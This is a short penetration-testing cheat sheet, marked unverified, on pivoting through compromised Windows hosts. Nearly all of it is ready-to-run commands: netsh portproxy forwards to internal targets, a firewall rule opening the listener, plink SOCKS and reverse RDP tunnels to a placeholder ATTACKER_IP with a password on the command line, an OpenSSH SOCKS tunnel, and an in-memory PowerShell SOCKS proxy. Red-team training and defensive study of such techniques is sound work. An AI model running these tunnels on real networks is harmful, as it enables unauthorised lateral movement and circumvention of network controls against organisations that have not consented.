---
title: Windows pivoting
description: Pivot from Windows hosts with built-in tools — netsh portproxy, plink, and the OpenSSH client — or an in-memory SOCKS proxy.
status: unverified
origin: tunneling/tunneling-pivoting.md §6, §11
related:
  - tunneling-and-pivoting/ssh
---

## Windows-native pivoting (no extra binaries)

```cmd
# netsh portproxy: forward WINPIVOT:PORT -> internal TARGET:PORT
netsh interface portproxy add v4tov4 listenport=PORT listenaddress=0.0.0.0 ^
      connectport=PORT connectaddress=TARGET_IP
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenport=PORT listenaddress=0.0.0.0
# Open the firewall for the listener if needed:
netsh advfirewall firewall add rule name=pp dir=in action=allow protocol=TCP localport=PORT

# plink (PuTTY) dynamic SOCKS / forwards from a Windows pivot
plink.exe -ssh -D 1080 USER@ATTACKER_IP
plink.exe -ssh -R 3389:127.0.0.1:3389 USER@ATTACKER_IP -pw PASS
```

## Windows native SSH & SOCKS (modern builds ship OpenSSH)

```powershell
ssh -D 1080 -N USER@ATTACKER_IP           # from the Windows pivot
# PowerShell Invoke-SocksProxy (in-memory SOCKS on the pivot)
Import-Module .\Invoke-SocksProxy.ps1; Invoke-SocksProxy -bindPort 1080
```
